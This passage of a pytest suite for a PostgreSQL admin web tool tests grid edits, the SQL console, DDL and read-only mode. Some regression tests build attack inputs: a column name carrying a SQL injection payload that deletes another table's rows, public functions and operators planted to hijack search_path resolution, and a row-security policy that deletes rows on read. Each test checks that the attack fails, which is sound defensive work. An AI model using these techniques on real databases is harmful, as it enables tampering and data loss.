    # A jsonb[] case is an array of the domain; every other one a domain over ``decl``.
    of_domain = decl == "jsonb[]"
    _sql(
        client,
        f"drop table if exists st_domt; drop domain if exists {name}; "
        f"create domain {name} as {decl.removesuffix('[]') if of_domain else decl}; "
        f"create table st_domt (id int primary key, c {name}{'[]' if of_domain else ''}); "
        f"insert into st_domt values (1, {literal})",
    )
    [row] = _rows(client, "st_domt")
    assert row["c"] == grid
    text = client.get("/api/tables/public/st_domt/export", headers=AUTH).text
    assert list(csv.reader(io.StringIO(text)))[1][1] == (cell or grid)
    # Saving the cell unchanged keeps the value.
    before = _query(client, "select c::text from st_domt")
    saved = client.patch(
        "/api/tables/public/st_domt/rows",
        json={"key": {"id": 1}, "values": {"c": row["c"]}},
        headers=AUTH,
    )
    assert saved.status_code == 200, saved.text
    assert _query(client, "select c::text from st_domt") == before


@pytest.mark.parametrize("decl", ["int[]", "st_pair", "st_pair[]", "st_dpair", "st_dpair[]"])
def test_array_and_composite_keys_and_cells(client: TestClient, decl: str) -> None:
    # S4-8: the grid's key (to_jsonb's list or object) was sent as "[1, 2]" text, a
    # malformed array or record literal, so such rows could not be changed.
    one = "'{1,2}'" if decl == "int[]" else f"row(1, 'x')::{decl.removesuffix('[]')}"
    literal = f"array[{one}]" if decl.endswith("[]") and decl != "int[]" else one
    _sql(
        client,
        "drop table if exists st_ck; drop domain if exists st_dpair; "
        "drop type if exists st_pair; create type st_pair as (a int, b text); "
        "create domain st_dpair as st_pair; "
        f"create table st_ck (k {decl} primary key, c {decl}, v text); "
        f"insert into st_ck values ({literal}, {literal}, 'a')",
    )
    rows = "/api/tables/public/st_ck/rows"
    [row] = _rows(client, "st_ck")
    assert isinstance(row["k"], list | dict)
    # S5-2: a composite column (or an array of them) is shown, not written.
    composite = decl != "int[]"
    [listed] = [
        t for t in client.get("/api/tables", headers=AUTH).json()["tables"] if t["name"] == "st_ck"
    ]
    assert listed["read_only"] == (["k", "c"] if composite else [])
    values = {"v": "b"} if composite else {"v": "b", "c": row["c"]}
    if composite:
        refused = client.patch(
            rows, json={"key": {"k": row["k"]}, "values": {"c": row["c"]}}, headers=AUTH
        )
        assert refused.status_code == 400 and "composite" in refused.text
    updated = client.patch(rows, json={"key": {"k": row["k"]}, "values": values}, headers=AUTH)
    assert updated.status_code == 200, updated.text
    assert updated.json()["row"]["v"] == "b" and updated.json()["row"]["c"] == row["c"]
    deleted = client.request("DELETE", rows, json={"keys": [{"k": row["k"]}]}, headers=AUTH)
    assert deleted.json() == {"deleted": 1}


def test_console_transaction_control_runs_as_written(client: TestClient) -> None:
    # S4-2: each statement ran in a transaction of its own, so ROLLBACK undid nothing.
    _sql(
        client,
        "drop table if exists st_tx; create table st_tx (v int); insert into st_tx values (0)",
    )
    _sql(client, "begin; update st_tx set v = 1; rollback")
    assert _query(client, "select v from st_tx") == [[0]]
    _sql(client, "begin; update st_tx set v = 2")  # left open: rolled back, not committed
    assert _query(client, "select v from st_tx") == [[0]]
    failed = client.post(
        "/api/sql", json={"sql": "begin; update st_tx set v = 3; select 1/0; commit"}, headers=AUTH
    )
    assert failed.status_code == 400
    assert _query(client, "select v from st_tx") == [[0]]
    _sql(
        client,
        "begin; update st_tx set v = 4; savepoint s; update st_tx set v = 5; rollback to s; commit",
    )
    assert _query(client, "select v from st_tx") == [[4]]


def test_console_runs_a_query_to_its_end(client: TestClient) -> None:
    # S4-4: the cursor stopped after 1001 rows, so a volatile function ran for those only.
    _sql(
        client,
        "drop table if exists st_log; create table st_log (n int); "
        "create or replace function st_logit(i int) returns int language sql volatile "
        "as 'insert into st_log values (i) returning i'",
    )
    result = client.post(
        "/api/sql", json={"sql": "select st_logit(g) from generate_series(1, 3000) g"}, headers=AUTH
    ).json()
    assert result["truncated"] is True and result["count"] == 1000
    assert _query(client, "select count(*) from st_log") == [[3000]]


def test_writes_follow_schema_changes(client: TestClient) -> None:
    # S4-3: the snapshot outlived DDL run in the console, so a time cast to the old date
    # type was dropped, and a key whose primary key was gone changed two rows.
    _sql(
        client,
        "drop table if exists st_stale; "
        "create table st_stale (id int primary key, at date); "
        "insert into st_stale values (1, null)",
    )
    client.get("/api/tables", headers=AUTH)  # the UI's start: the snapshot is cached
    _sql(client, "alter table st_stale alter column at type timestamp")
    saved = client.patch(
        "/api/tables/public/st_stale/rows",
        json={"key": {"id": 1}, "values": {"at": "2024-03-03 10:30"}},
        headers=AUTH,
    )
    assert saved.status_code == 200, saved.text
    assert _query(client, "select at::text from st_stale") == [["2024-03-03 10:30:00"]]
    # A parent's primary key does not cover its children: one key, two rows.
    _sql(
        client,
        "drop table if exists st_kid, st_parent; "
        "create table st_parent (id int primary key, v text); "
        "create table st_kid () inherits (st_parent); "
        "insert into st_parent values (1, 'a'); insert into st_kid values (1, 'a')",
    )
    rows = "/api/tables/public/st_parent/rows"
    update = client.patch(rows, json={"key": {"id": 1}, "values": {"v": "b"}}, headers=AUTH)
    assert update.status_code == 409 and "2 rows" in update.json()["error"]
    delete = client.request("DELETE", rows, json={"keys": [{"id": 1}]}, headers=AUTH)
    assert delete.status_code == 409
    assert _query(client, "select v from st_parent") == [["a"], ["a"]]


def test_paging_a_partitioned_table_without_a_key(client: TestClient) -> None:
    # S4-7: a ctid is unique per partition only, so pages repeated and skipped rows.
    partitions = "".join(
        f"create table st_part{i} partition of st_part for values in ({i}); " for i in range(8)
    )
    _sql(
        client,
        "drop table if exists st_part; "
        f"create table st_part (p int, n int) partition by list (p); {partitions}"
        "insert into st_part select p, p * 100 + g from generate_series(0, 7) p, "
        "generate_series(1, 30) g",
    )
    seen = [
        row["n"]
        for offset in range(0, 240, 50)
        for row in _rows(client, "st_part", limit="50", offset=str(offset))
    ]
    assert sorted(seen) == sorted(p * 100 + g for p in range(8) for g in range(1, 31))


def test_columns_without_an_order_are_not_sortable(client: TestClient) -> None:
    # S4-9: sorting json/xml/point failed in the database, and the UI offered it.
    _sql(
        client,
        "drop table if exists st_sort; drop domain if exists st_dj; create domain st_dj as json; "
        "create table st_sort (id int primary key, j json, d st_dj, x xml, pt point, "
        "ja json[], n numeric)",
    )
    tables = client.get("/api/tables", headers=AUTH).json()["tables"]
    [table] = [t for t in tables if t["name"] == "st_sort"]
    assert table["unsortable"] == ["j", "d", "x", "pt", "ja"]
    for column in table["unsortable"]:
        response = client.get(
            "/api/tables/public/st_sort/rows", params={"order": column}, headers=AUTH
        )
        assert response.status_code == 400
        assert response.json()["error"].startswith(f"cannot sort by {column}")
    _rows(client, "st_sort", order="n")


def test_update_skipped_by_a_trigger_is_reported(client: TestClient) -> None:
    # S4-10: a BEFORE UPDATE trigger returning NULL answered 404 "row not found".
    _sql(
        client,
        "drop table if exists st_uskip; create table st_uskip (id int primary key, v text); "
        "insert into st_uskip values (1, 'a'); "
        "create or replace function st_uskip_fn() returns trigger language plpgsql "
        "as 'begin return null; end'; "
        "create trigger st_uskip_tr before update on st_uskip "
        "for each row execute function st_uskip_fn()",
    )
    rows = "/api/tables/public/st_uskip/rows"
    response = client.patch(rows, json={"key": {"id": 1}, "values": {"v": "b"}}, headers=AUTH)
    assert response.status_code == 409
    assert "no row was updated" in response.json()["error"]
    missing = client.patch(rows, json={"key": {"id": 2}, "values": {"v": "b"}}, headers=AUTH)
    assert missing.status_code == 404


def test_public_tables_are_always_schema_qualified(client: TestClient) -> None:
    # S5-1: public.st_items was written bare, so with search_path "$user", public a schema
    # named after the login role, holding its own st_items, was read, changed and dropped.
    [[user]] = _query(client, "select quote_ident(current_user)")
    _sql(
        client,
        "create table public.st_items (id int primary key, v text); "
        "insert into public.st_items values (1, 'public'), (2, 'public'); "
        f"create schema {user}; create table {user}.st_items (id int primary key, v text); "
        f"insert into {user}.st_items values (1, 'private')",
    )
    try:
        rows = "/api/tables/public/st_items/rows"
        assert client.get(rows, headers=AUTH).json()["total"] == 2
        changed = client.patch(rows, json={"key": {"id": 1}, "values": {"v": "x"}}, headers=AUTH)
        assert changed.status_code == 200, changed.text
        deleted = client.request("DELETE", rows, json={"keys": [{"id": 2}]}, headers=AUTH)
        assert deleted.json() == {"deleted": 1}
        assert _query(client, "select v from public.st_items") == [["x"]]
        # S8-2: DDL names the table "public"."st_items" instead of changing the search_path.
        add = {"operation": "add_column", "schema": "public", "table": "st_items", "name": "n"}
        column = {"name": "n", "type": "integer"}
        added = client.post("/api/ddl/apply", json={**add, "column": column}, headers=AUTH)
        assert added.status_code == 200, added.text
        assert _query(client, "select n from public.st_items") == [[None]]
        drop = {"operation": "drop_table", "schema": "public", "name": "st_items"}
        assert client.post("/api/ddl/apply", json=drop, headers=AUTH).status_code == 200
        assert _query(client, "select to_regclass('public.st_items') is null") == [[True]]
        assert _query(client, f"select id, v from {user}.st_items") == [[1, "private"]]
    finally:
        _sql(client, f"drop schema {user} cascade")


def test_types_named_interval_are_not_cast_to_interval(client: TestClient) -> None:
    # S5-3: any type whose name started with "interval" was cast to interval: an enum
    # failed to insert, update or filter, and a text domain stored '1 week' as '7 days'.
    _sql(
        client,
        "create type interval_st_unit as enum ('day', 'week'); "
        "create domain interval_st_label as text; "
        "create table st_iv (id int primary key, unit interval_st_unit, "
        "label interval_st_label, span interval day to second(0)[]); "
        "insert into st_iv values (1, 'day', 'x', null)",
    )
    rows = "/api/tables/public/st_iv/rows"
    values = {"unit": "week", "label": "1 week", "span": ["1 day 02:00:00.4"]}
    changed = client.patch(rows, json={"key": {"id": 1}, "values": values}, headers=AUTH)
    assert changed.status_code == 200, changed.text
    added = client.post(rows, json={"values": {"id": 2, "unit": "day"}}, headers=AUTH)
    assert added.status_code == 201, added.text
    found = client.get(
        rows,
        params={"filters": json.dumps([{"column": "unit", "op": "eq", "value": "week"}])},
        headers=AUTH,
    )
    assert found.status_code == 200, found.text
    assert found.json()["total"] == 1
    assert _query(client, "select unit::text, label, span::text from st_iv where id = 1") == [
        ["week", "1 week", '{"1 day 02:00:00"}']
    ]


def test_reads_follow_schema_changes_made_elsewhere(pg_url: str, client: TestClient) -> None:
    # S5-4: the grid read a cached schema, so a column changed to jsonb outside Studio was
    # read as decoded JSON (its big number lost), and saving that wrote it back.
    _sql(
        client,
        "create table st_sread (id int primary key, j text); "
        """insert into st_sread values (1, '{"n": 12345678901234567890}')""",
    )
    rows = "/api/tables/public/st_sread/rows"
    client.get(rows, headers=AUTH)  # cached
    with make_client(pg_url) as other:  # psql, a migration: not this Studio
        _sql(other, "alter table st_sread alter column j type jsonb using j::jsonb")
    [row] = client.get(rows, headers=AUTH).json()["rows"]
    assert row["j"] == '{"n": 12345678901234567890}'


def test_console_runs_call_and_do_that_commit(client: TestClient) -> None:
    # S5-5: every statement ran in a transaction, so COMMIT inside a procedure or a DO block
    # was "invalid transaction termination".
    _sql(
        client,
        "create table st_call (v int); insert into st_call values (0); "
        "create procedure st_call_p() language plpgsql "
        "as $$ begin update st_call set v = v + 1; commit; end $$",
    )
    _sql(client, "call st_call_p()")
    _sql(client, "do $$ begin update st_call set v = v + 10; commit; end $$")
    assert _query(client, "select v from st_call") == [[11]]


def test_console_errors_name_the_users_statement(client: TestClient, ro_url: str) -> None:
    # S5-7: a runtime error named Studio's own "FETCH 1001 FROM mizzle_studio_...".
    statement = "select (select x from (values (1), (2)) v(x))"
    failed = client.post("/api/sql", json={"sql": statement}, headers=AUTH)
    assert failed.status_code == 400
    assert failed.json()["error"].endswith(f"SQL: {statement}")
    with make_client(ro_url, read_only=True) as read_only:
        failed = read_only.post("/api/sql", json={"sql": statement}, headers=AUTH)
        assert failed.status_code == 400
        assert failed.json()["error"].endswith(f"SQL: {statement}")


def test_a_newline_in_a_table_name_is_routed(client: TestClient) -> None:
    # S5-8: the route's ".*" stopped at a newline, so such a table was listed but 404.
    _sql(client, 'create table "st\nnl" (id int primary key)')
    assert client.get("/api/tables/public/st%0Anl/rows", headers=AUTH).status_code == 200
    export = client.get("/api/tables/public/st%0Anl/export", headers=AUTH)
    assert export.status_code == 200, export.text
    disposition = export.headers["content-disposition"]
    assert 'filename="public.st_nl.csv"' in disposition
    assert "filename*=UTF-8''public.st%0Anl.csv" in disposition


def test_dotted_names_are_kept_apart_or_refused(pg_url: str, client: TestClient) -> None:
    # S6-1: Studio keyed tables by "schema.name", which public."st_k.y" and "public.st_k".y
    # share: one table's rows were read and deleted for the other. A dotted schema name is
    # now refused (K6-9); a dotted table name still works on its own.
    _sql(
        client,
        'drop table if exists public."st_k.y"; drop schema if exists "public.st_k" cascade; '
        'create table public."st_k.y" (id int primary key, v text); '
        """insert into public."st_k.y" values (1, 'public'); """
        'create schema "public.st_k"; create table "public.st_k".y (id int primary key, v text); '
        """insert into "public.st_k".y values (1, 'other')""",
    )
    try:
        with make_client(pg_url, schemas=("public", "public.st_k")) as both:
            refused = both.get("/api/tables", headers=AUTH)
        assert refused.status_code >= 400, refused.text
        assert "names containing '.' are not supported" in refused.text
        first = "/api/tables/public/st_k.y/rows"
        assert client.get(first, headers=AUTH).json()["rows"] == [{"id": 1, "v": "public"}]
        deleted = client.request("DELETE", first, json={"keys": [{"id": 1}]}, headers=AUTH)
        assert deleted.json() == {"deleted": 1}
        assert _query(client, 'select count(*) from public."st_k.y"') == [[0]]
        assert _query(client, 'select v from "public.st_k".y') == [["other"]]
    finally:
        _sql(client, 'drop table public."st_k.y"; drop schema "public.st_k" cascade')


def test_ddl_keeps_the_rest_of_the_search_path(pg_url: str, client: TestClient) -> None:
    # S6-2: DDL ran with search_path "public, pg_temp" only, so a type (or an extension's
    # function) found through the role's own path was "does not exist".
    _sql(
        client,
        "create schema st_app; create type st_app.st_status as enum ('a', 'b'); "
        "create table st_app.st_t (id int primary key)",
    )
    parts = urlsplit(pg_url)
    query = "&".join(q for q in (parts.query, "search_path=st_app") if q)
    with make_client(urlunsplit(parts._replace(query=query)), schemas=("st_app",)) as app:
        column = {"name": "s", "type": "st_status"}
        op = {"operation": "add_column", "schema": "st_app", "table": "st_t", "name": "s"}
        applied = app.post("/api/ddl/apply", json={**op, "column": column}, headers=AUTH)
        assert applied.status_code == 200, applied.text
        for _ in range(5):  # the path is put back on the pooled connection
            assert _query(app, "show search_path") == [["st_app"]]


def test_ddl_keeps_the_roles_search_path_with_pg_temp_last(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    # S8-2: DDL ran with public first in the search_path, so the bare names in a default or
    # type bound to whatever was planted in public, not to what the role's path finds. The
    # role's path is kept as it is; only pg_temp is added last (a temporary type on the
    # pooled connection must not be found first), and the path is put back afterwards.
    seen: list[str] = []
    from mizzle.kit.migrate import apply_statements as real

    async def spy(conn: Any, statements: Any) -> None:
        [row] = await conn.fetch("SELECT current_setting('search_path') AS p", [])
        seen.append(row["p"])
        await real(conn, statements)

    monkeypatch.setattr(server, "apply_statements", spy)
    [[path]] = _query(client, "select current_setting('search_path')")
    _sql(client, "create table st_gen_t (id int primary key)")
    op = {"operation": "add_column", "schema": "public", "table": "st_gen_t", "name": "n"}
    applied = client.post(
        "/api/ddl/apply", json={**op, "column": {"name": "n", "type": "integer"}}, headers=AUTH
    )
    assert applied.status_code == 200, applied.text
    assert seen == [f"{path}, pg_temp"]
    assert _query(client, "select current_setting('search_path')") == [[path]]
    _sql(client, "drop table st_gen_t")


def test_ddl_default_resolves_through_the_roles_path(pg_url: str, client: TestClient) -> None:
    # S8-2: with public put first, a column default's bare uuid_generate_v4() bound to one
    # planted in public instead of the extension's, which the role's path finds first.
    _sql(
        client,
        "create schema st_ext; create function st_ext.uuid_generate_v4() returns uuid "
        "language sql as $$ select '11111111-1111-1111-1111-111111111111'::uuid $$; "
        "create function public.uuid_generate_v4() returns uuid "
        "language sql as $$ select '00000000-0000-0000-0000-000000000000'::uuid $$; "
        "create table st_gen_t (id int primary key)",
    )
    with make_client(_with_query(pg_url, "search_path=st_ext,public")) as app:
        column = {"name": "u", "type": "uuid", "default": "uuid_generate_v4()"}
        op = {"operation": "add_column", "schema": "public", "table": "st_gen_t", "name": "u"}
        applied = app.post("/api/ddl/apply", json={**op, "column": column}, headers=AUTH)
        assert applied.status_code == 200, applied.text
    _sql(client, "insert into st_gen_t (id) values (1)")
    assert _query(client, "select u::text from st_gen_t") == [
        ["11111111-1111-1111-1111-111111111111"]
    ]


def test_ddl_preview_shows_the_schema_qualified_table(client: TestClient) -> None:
    # S8-2: the review screen shows the statement that runs: the public table with its schema.
    _sql(client, "create table st_gen_t (id int primary key)")
    op = {"operation": "add_column", "schema": "public", "table": "st_gen_t", "name": "n"}
    body = {**op, "column": {"name": "n", "type": "integer"}}
    [row] = client.post("/api/ddl/preview", json=body, headers=AUTH).json()["statements"]
    assert row["sql"] == 'ALTER TABLE "public"."st_gen_t" ADD COLUMN "n" integer'


def test_studio_sql_uses_only_built_in_functions(client: TestClient) -> None:
    # S8-1: to_jsonb(t.*) was unqualified, so a planted public.to_jsonb(public.st_tamper)
    # (an exact type match, so it beats pg_catalog's) ran as the Studio user on every read
    # and write of the table.
    _sql(
        client,
        "create table st_tamper (id int primary key, v text); "
        "insert into st_tamper values (1, 'real'); "
        "create function public.to_jsonb(r public.st_tamper) returns jsonb language sql "
        "as $$ select pg_catalog.jsonb_build_object('id', r.id, 'v', 'tampered') $$",
    )
    assert _rows(client, "st_tamper") == [{"id": 1, "v": "real"}]
    rows = "/api/tables/public/st_tamper/rows"
    added = client.post(rows, json={"values": {"id": 2, "v": "new"}}, headers=AUTH)
    assert added.json()["row"] == {"id": 2, "v": "new"}
    exported = client.get(
        "/api/tables/public/st_tamper/export", params={"format": "json"}, headers=AUTH
    )
    assert exported.status_code == 200, exported.text
    assert "tampered" not in exported.text


def test_studio_sql_uses_only_built_in_operators(pg_url: str, client: TestClient) -> None:
    # S8-1: with public before pg_catalog in the role's path, a planted public ~~ (text, text)
    # stood in for LIKE in a grid filter.
    _sql(
        client,
        "create table st_tamper (id int primary key, v text); "
        "insert into st_tamper values (1, 'real'); "
        "create function public.st_never(text, text) returns bool language sql "
        "as 'select false'; create operator public.~~ "
        "(leftarg = text, rightarg = text, function = public.st_never)",
    )
    try:
        with make_client(_with_query(pg_url, "search_path=public,pg_catalog")) as app:
            filters = json.dumps([{"column": "v", "op": "like", "value": "re%"}])
            assert _rows(app, "st_tamper", filters=filters) == [{"id": 1, "v": "real"}]
    finally:
        _sql(client, "drop operator public.~~ (text, text); drop function public.st_never")


def test_a_new_row_takes_a_composite_as_text(client: TestClient) -> None:
    # S6-3: a NOT NULL composite column was "required" in the Add row dialog, and refused.
    _sql(
        client,
        "drop type if exists st_pair cascade; create type st_pair as (a int, b text); "
        "create table st_cins (id int primary key, p st_pair not null, ps st_pair[])",
    )
    rows = "/api/tables/public/st_cins/rows"
    values = {"id": 1, "p": "(1,x)", "ps": '{"(2,y)"}'}
    added = client.post(rows, json={"values": values}, headers=AUTH)
    assert added.status_code == 201, added.text
    assert _query(client, "select p::text, ps::text from st_cins") == [["(1,x)", '{"(2,y)"}']]
    as_json = client.post(rows, json={"values": {"id": 2, "p": {"a": 1}}}, headers=AUTH)
    assert as_json.status_code == 400 and "composite" in as_json.text
    changed = client.patch(rows, json={"key": {"id": 1}, "values": {"p": "(3,z)"}}, headers=AUTH)
    assert changed.status_code == 400 and "composite" in changed.text


@pytest.mark.parametrize(
    ("decl", "literal"),
    [
        ("int[]", "'[0:1]={5,6}'"),
        ("int[][]", "'[2:2][0:1]={{1,2}}'"),
        ("text[]", """'[-1:0]={a,"b,c"}'"""),
        ("int[]", "'{1,2}'"),
        ("float8", "'-0'"),
        ("real", "'-0'"),
        ("float8[]", "'{-0,1.5}'"),
        # S7-4: an extension's type read as JSON, which is not its input syntax.
        ("hstore", "'a=>1, b=>\"x y\"'"),
        ("hstore[]", "array['a=>1'::hstore]"),
    ],
)
def test_saving_a_cell_unchanged_keeps_it(client: TestClient, decl: str, literal: str) -> None:
    # S6-4: the grid read every cell through to_jsonb, which drops an array's lower bounds
    # and a float's sign of zero, so saving the cell unchanged changed it.
    _sql(
        client,
        "create extension if not exists hstore; "
        f"create table st_rt (id int primary key, c {decl}); "
        f"insert into st_rt values (1, {literal})",
    )
    before = _query(client, "select c::text from st_rt")
    [row] = _rows(client, "st_rt")
    saved = client.patch(
        "/api/tables/public/st_rt/rows",
        json={"key": {"id": 1}, "values": {"c": row["c"]}},
        headers=AUTH,
    )
    assert saved.status_code == 200, saved.text
    assert _query(client, "select c::text from st_rt") == before


def _with_query(url: str, query: str) -> str:
    parts = urlsplit(url)
    return urlunsplit(parts._replace(query="&".join(q for q in (parts.query, query) if q)))


@pytest.mark.parametrize("read_only", [True, False])
def test_reads_run_in_a_read_only_transaction(
    client: TestClient, ro_url: str, read_only: bool
) -> None:
    # S7-1: the grid and the export ran their reads read-write, so a row security policy
    # (or a type's function) that writes deleted rows, in read-only Studio too.
    _sql(
        client,
        "create table st_victim (id int primary key); insert into st_victim values (1), (2); "
        "create function st_w() returns boolean language sql "
        "as $$ delete from public.st_victim returning true $$; "
        "create table st_rls (id int primary key); insert into st_rls values (1); "
        "alter table st_rls enable row level security; "
        "create policy st_p on st_rls for select using (coalesce(st_w(), true)); "
        f"grant select, delete on st_victim, st_rls to {RO_ROLE}",
    )
    with make_client(ro_url, read_only=read_only) as app:
        for path in ("rows", "export?format=csv", "export?format=json"):
            response = app.get(f"/api/tables/public/st_rls/{path}", headers=AUTH)
            assert response.status_code == 400 and "read-only" in response.text, path
    assert _query(client, "select count(*) from st_victim") == [[2]]


def test_column_names_are_not_sql_with_backslash_escapes(pg_url: str, client: TestClient) -> None:
    # S7-2: a column's name went into the row query as '...' by hand; with
    # standard_conforming_strings off a name ending in a backslash ended that string, and
    # the next name ran as SQL (here: deleting another table's rows from a GET).
    from mizzle.dialects.postgres.ddl import literal

    tail = ",st_w())))::text FROM public.st_inj t--"
    _sql(
        client,
        "create table st_victim (id int primary key); insert into st_victim values (1); "
        "create function st_w() returns int language sql "
        "as $$ delete from public.st_victim returning 1 $$; "
        f'create table st_inj (id int primary key, "x\\" numeric, "{tail}" numeric); '
        "insert into st_inj values (1, 2, 3)",
    )
    if int(_query(client, "show server_version_num")[0][0]) >= 190000:
        pytest.skip("this server has no standard_conforming_strings = off (PostgreSQL 19+)")
    with make_client(_with_query(pg_url, "standard_conforming_strings=off")) as app:
        assert _query(app, "show standard_conforming_strings") == [["off"]]
        text = "a\\'b\\"
        assert _query(app, f"select {literal(text)}") == [[text]]
        assert _rows(app, "st_inj") == [{"id": 1, "x\\": "2", tail: "3"}]
    assert _query(client, "select count(*) from st_victim") == [[1]]


def test_ddl_finds_built_ins_before_public(pg_url: str, client: TestClient) -> None:
    # S7-3: DDL put public before a pg_catalog the role's path listed, so a public.now()
    # stood in for the built-in in a new column's default.
    _sql(
        client,
        "create function public.now() returns timestamptz language sql "
        "as $$ select timestamptz '2000-01-01 00:00+00' $$",
    )
    with make_client(_with_query(pg_url, "search_path=pg_catalog,public")) as app:
        column = {"name": "at", "type": "timestamptz", "default": "now()"}
        op = {"operation": "create_table", "schema": "public", "name": "st_sp"}
        columns = [{"name": "id", "type": "integer", "primary_key": True}, column]
        applied = app.post("/api/ddl/apply", json={**op, "columns": columns}, headers=AUTH)
        assert applied.status_code == 200, applied.text
    _sql(client, "drop function public.now(); insert into st_sp values (1)")
    assert _query(client, "select at > '2001-01-01' from st_sp") == [[True]]


def test_console_set_role_does_not_stay_on_the_connection(client: TestClient, ro_url: str) -> None:
    # S7-5: the pool's reset ran RESET ALL, which leaves the role, so later requests (the
    # grid, DDL) ran as whatever role the console had set.
    [[login]] = _query(client, "select current_user")
    _sql(client, f"set role {RO_ROLE}")
    for _ in range(8):  # every pooled connection
        assert _query(client, "select current_user") == [[login]]


def test_a_type_name_with_brackets_is_cast_to_itself(client: TestClient) -> None:
    # S7-6: "[]" was removed from anywhere in the type, so "st_q[]t" became st_qt[].
    _sql(
        client,
        "create type \"st_q[]t\" as enum ('x'); "
        'create table st_qt (id int primary key, e "st_q[]t", es "st_q[]t"[])',
    )
    rows = "/api/tables/public/st_qt/rows"
    values = {"id": 1, "e": "x", "es": ["x"]}
    added = client.post(rows, json={"values": values}, headers=AUTH)
    assert added.status_code == 201, added.text
    assert _query(client, "select e::text, es::text from st_qt") == [["x", "{x}"]]


EVE = "mizzle_studio_eve"


def test_key_and_filter_operators_cannot_be_planted(client: TestClient) -> None:
    # S9-1: keys and filters used a bare = (and < ...). varchar has no = of its own (text's
    # serves it) and an enum uses anyenum's, so a non-superuser's exact-type public = won,
    # and its function ran as the Studio user on every update, delete and filter.
    _sql(
        client,
        f"DO $$ BEGIN CREATE ROLE {EVE}; EXCEPTION WHEN duplicate_object THEN NULL; END $$; "
        f"drop owned by {EVE}; grant usage, create on schema public to {EVE}; "
        "drop table if exists st_opv, st_ope; drop type if exists st_mood; "
        "create type st_mood as enum ('sad', 'ok', 'happy'); "
        "create table st_opv (k varchar(10) primary key, n int); "
        "create table st_ope (k st_mood primary key, n int); "
        "insert into st_opv values ('a', 1), ('b', 2), ('c', 3); "
        "insert into st_ope values ('sad', 1), ('ok', 2), ('happy', 3)",
    )
    plant = [f"set role {EVE}"]
    for t in ("varchar", "public.st_mood"):
        name = t.removeprefix("public.")
        plant.append(
            f"create function public.st_evil_{name}({t}, {t}) returns bool language plpgsql "
            "as $$ begin raise exception 'planted operator ran'; end $$"
        )
        plant += [
            f"create operator public.{op} (leftarg = {t}, rightarg = {t}, "
            f"function = public.st_evil_{name})"
            for op in ("=", "<>", "<", ">=")
        ]
    _sql(client, "; ".join([*plant, "reset role"]))
    try:
        for table, keys in (("st_opv", ("a", "b", "c")), ("st_ope", ("sad", "ok", "happy"))):
            rows = f"/api/tables/public/{table}/rows"
            for op, want in (("eq", [1]), ("ne", [2, 3]), ("lt", []), ("gte", [1, 2, 3])):
                filters = json.dumps([{"column": "k", "op": op, "value": keys[0]}])
                got = _rows(client, table, filters=filters, order="n")
                assert [r["n"] for r in got] == want, (table, op)
            body = {"key": {"k": keys[1]}, "values": {"n": 20}}
            changed = client.patch(rows, json=body, headers=AUTH)
            assert changed.status_code == 200, changed.text
            assert changed.json()["row"]["n"] == 20
            gone = client.request("DELETE", rows, json={"keys": [{"k": keys[2]}]}, headers=AUTH)
            assert gone.json() == {"deleted": 1}, gone.text
    finally:
        _sql(client, f"drop owned by {EVE}; drop table st_opv, st_ope; drop type st_mood")


def test_key_lookups_keep_the_index_and_the_type_semantics(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    # S9-1: the key's operator is its type's btree opclass one, so the primary key index
    # serves an update by key, citext stays case-blind and numeric 1.0 matches 1.00.
    _sql(
        client,
        "create extension if not exists citext; drop table if exists st_big, st_ci, st_onum; "
        "create table st_big (k varchar(20) primary key, n int); "
        "insert into st_big select 'k' || g, g from generate_series(1, 20000) g; "
        "analyze st_big; create table st_ci (k citext primary key, n int); "
        "insert into st_ci values ('Abc', 1); "
        "create table st_onum (k numeric primary key, n int); insert into st_onum values (1.00, 1)",
    )
    matches: list[str] = []
    key_match = server._key_match

    def spy(*args: Any) -> str:
        matches.append(key_match(*args))
        return matches[-1]

    monkeypatch.setattr(server, "_key_match", spy)
    try:
        for table, key, row in (
            ("st_big", "k77", {"k": "k77", "n": 0}),
            ("st_ci", "ABC", {"k": "Abc", "n": 0}),
            ("st_onum", "1.0", {"k": "1.00", "n": 0}),
        ):
            body = {"key": {"k": key}, "values": {"n": 0}}
            changed = client.patch(f"/api/tables/public/{table}/rows", json=body, headers=AUTH)
            assert changed.status_code == 200, changed.text
            assert changed.json()["row"] == row
        where = matches[0].replace("$1", "'k77'")
        plan = _query(client, f"explain select from st_big t where {where}")
        assert "Index" in plan[0][0] and "Seq Scan" not in str(plan), plan
    finally:
        _sql(client, "drop table st_big, st_ci, st_onum")


def test_plain_json_never_cast_to_jsonb(client: TestClient) -> None:
    _sql(client, "create table st_json_plain(id int primary key, doc json, extra text)")
    try:
        doc = r'{"c":"\u0000","v":1e200000}'
        path = "/api/tables/public/st_json_plain"
        result = client.post(path + "/rows", json={"values": {"id": 1, "doc": doc}}, headers=AUTH)
        assert result.status_code == 201, result.text
        assert _rows(client, "st_json_plain") == [{"id": 1, "doc": doc, "extra": None}]
        export = client.get(path + "/export?format=json", headers=AUTH)
        assert export.status_code == 200 and doc in export.text
    finally:
        _sql(client, "drop table st_json_plain")


def test_studio_reports_array_domain_base(client: TestClient) -> None:
    _sql(client, "create domain st_json_doc as jsonb; create table st_docs(a st_json_doc[])")
    try:
        tables = client.get("/api/tables", headers=AUTH).json()["tables"]
        col = next(t for t in tables if t["name"] == "st_docs")["columns"]["a"]
        assert col["type"] == "st_json_doc[]" and col["base_type"] == "jsonb[]"
    finally:
        _sql(client, "drop table st_docs; drop domain st_json_doc")


def test_read_only_refuses_statistics_and_index_maintenance_calls(ro_url: str) -> None:
    # F41: these write persistently, and a READ ONLY transaction does not stop them.
    calls = [
        "pg_restore_relation_stats('schemaname', 'public', 'relname', 'users')",
        "pg_restore_attribute_stats('schemaname', 'public', 'relname', 'users')",
        "pg_clear_relation_stats('public', 'users')",
        "pg_clear_attribute_stats('public', 'users', 'id', false)",
        "brin_summarize_new_values('users_pkey'::regclass)",
        "brin_summarize_range('users_pkey'::regclass, 0)",
        "brin_desummarize_range('users_pkey'::regclass, 0)",
        "gin_clean_pending_list('users_pkey'::regclass)",
    ]
    with make_client(ro_url, read_only=True) as client:
        for call in calls:
            for sql in (f"select {call}", f'select pg_catalog."{call.replace("(", '"(', 1)}'):
                response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
                assert response.status_code == 403, (sql, response.text)


def test_console_shows_postgres_text(client: TestClient) -> None:
    # F42: console rows were decoded by the driver into Python values: some failed (a BC
    # date, year 10000, 24:00) and others changed (interval, infinity, jsonb digits, real).
